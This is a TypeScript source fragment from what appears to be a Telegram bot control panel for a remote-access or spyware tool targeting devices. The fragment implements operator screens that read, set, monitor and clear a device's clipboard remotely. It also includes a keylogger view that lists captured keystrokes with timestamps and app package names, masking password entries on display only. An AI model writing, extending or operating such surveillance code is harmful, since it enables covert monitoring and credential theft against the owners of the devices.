  const state = outcome.status === 'responded' ? (running ? '🟢 Monitor running on device' : '⚪ Monitor stopped on device') : commandOutcomeMessage(outcome, 'Clipboard status', 'Device offline. Status queued.', 'Status requested');
  return {
    text: ['<b>📊 Clipboard monitor</b>', '', state].join('\n'),
    keyboard: {
      inline_keyboard: [
        [
          { text: '▶️ Start', callback_data: `clmon:${deviceId}:1` },
          { text: '⏹️ Stop', callback_data: `clmon:${deviceId}:0` },
        ],
        [{ text: '🔄 Refresh', callback_data: `clipstat:${deviceId}` }],
        [{ text: '⬅️ Clipboard', callback_data: `clip:${deviceId}:0` }],
      ],
    },
  };
}

export async function clipboardRead(ctx: BotContext, deviceId: string): Promise<Screen> {
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'clipboard', 'read', {}, 12_000);
  const latest = lastClipboardText(deviceId);
  return {
    text: [
      commandOutcomeMessage(outcome, 'Clipboard read', 'Device offline. Read queued.', 'Clipboard read'),
      '',
      `Latest stored: <code>${esc(shortText(latest, 500) || 'N/A')}</code>`,
    ].join('\n'),
  };
}

export function clipboardSetPrompt(ctx: BotContext, deviceId: string): Screen {
  setMode(ctx.chatId, 'clipboard_set', { deviceId });
  return {
    text: '📝 Set clipboard\n\nSend the text.',
    keyboard: { inline_keyboard: [[{ text: '❌ Cancel', callback_data: `clip:${deviceId}:0` }]] },
  };
}

export async function clipboardSetSubmit(ctx: BotContext, deviceId: string, text: string): Promise<Screen> {
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'clipboard', 'set', { text }, 12_000);
  return { text: commandOutcomeMessage(outcome, 'Clipboard set', 'Device offline. Set queued.', 'Clipboard set') };
}

export async function clipboardMonitor(ctx: BotContext, deviceId: string, enabled: boolean): Promise<Screen> {
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'clipboard', enabled ? 'start' : 'stop', {}, 12_000);
  return { text: commandOutcomeMessage(outcome, enabled ? 'Monitor start' : 'Monitor stop', 'Device offline. Command queued.', enabled ? 'Clipboard monitoring started' : 'Clipboard monitoring stopped') };
}

export async function clipboardClear(ctx: BotContext, deviceId: string): Promise<Screen> {
  clearClipboardEvents(deviceId);
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'clipboard', 'clear', {}, 12_000);
  return { text: `${commandOutcomeMessage(outcome, 'Clipboard clear', 'Device offline. Clear queued.', 'Clipboard cleared on device')}\n\nPanel events cleared.` };
}

export function clipboardDetailScreen(ctx: BotContext, deviceId: string, index: number): Screen {
  const events = getList(ctx.state, `clip:${deviceId}`);
  const event = events[index] as Item | undefined;
  if (!event) return { text: '⚠️ Event no longer available.' };
  return {
    text: [
      '<b>📋 Clipboard event</b>',
      '',
      `Time: ${fmtDate(event.timestamp)}`,
      `Length: ${na(event.length)}`,
      '',
      `<code>${esc(shortText(event.text, 500) || 'N/A')}</code>`,
    ].join('\n'),
    keyboard: {
      inline_keyboard: [
        [{ text: '🗑️ Delete', callback_data: `cldel:${deviceId}:${index}` }],
        [{ text: '⬅️ Clipboard', callback_data: `clip:${deviceId}:0` }],
      ],
    },
  };
}

export function clipboardDelete(ctx: BotContext, deviceId: string, index: number): Screen {
  const events = getList(ctx.state, `clip:${deviceId}`);
  const event = events[index] as Item | undefined;
  if (!event) return { text: '⚠️ Event no longer available.' };
  const timestamp = new Date(String(event.timestamp ?? Date.now()));
  deleteClipboardEvent(deviceId, timestamp, (event.text as string) ?? null);
  return { text: '🗑️ Event removed from panel storage.', keyboard: { inline_keyboard: [[{ text: '⬅️ Clipboard', callback_data: `clip:${deviceId}:0` }]] } };
}

const KEYS_PAGE_SIZE = 10;

export function keyloggerScreen(ctx: BotContext, deviceId: string, page: number): Screen {
  if (!hasPerm(ctx.session.sessionUser, 'keylogger')) return permDenied('keylogger');
  const { items, total } = listKeystrokes(deviceId, 200);
  const pages = Math.max(1, Math.ceil(items.length / KEYS_PAGE_SIZE));
  const safePage = Math.min(Math.max(0, page), pages - 1);
  const slice = items.slice(safePage * KEYS_PAGE_SIZE, safePage * KEYS_PAGE_SIZE + KEYS_PAGE_SIZE);
  const lines = slice.map((raw) => {
    const k = raw as Item;
    const masked = k.isPassword === true ? '••••••' : String(k.keyText ?? '');
    return `<i>${esc(fmtDate(k.timestamp))}</i> [${esc(shortText(k.package, 16))}] ${esc(shortText(masked, 40))}`;
  });
  const nav = pageNav(`klp:${deviceId}`, safePage, items.length, KEYS_PAGE_SIZE, { text: '⬅️ Device', callback_data: `dev:${deviceId}` });
  nav.inline_keyboard.splice(nav.inline_keyboard.length - 1, 0, [{ text: '📊 Status', callback_data: `klstat:${deviceId}` }]);
  return {
    text: [`<b>⌨️ Keylogger</b> (${total})`, '', lines.length > 0 ? lines.join('\n') : 'No keystrokes yet.'].join('\n'),
    keyboard: nav,
  };
}

export async function keyloggerStatus(ctx: BotContext, deviceId: string): Promise<Screen> {
  const outcome = await runDeviceCommand(ctx.session.sessionUser, deviceId, 'keylogger', 'status', {}, 12_000);
  return { text: commandOutcomeMessage(outcome, 'Keylogger status', 'Device offline. Status queued.', 'Status requested') };
}

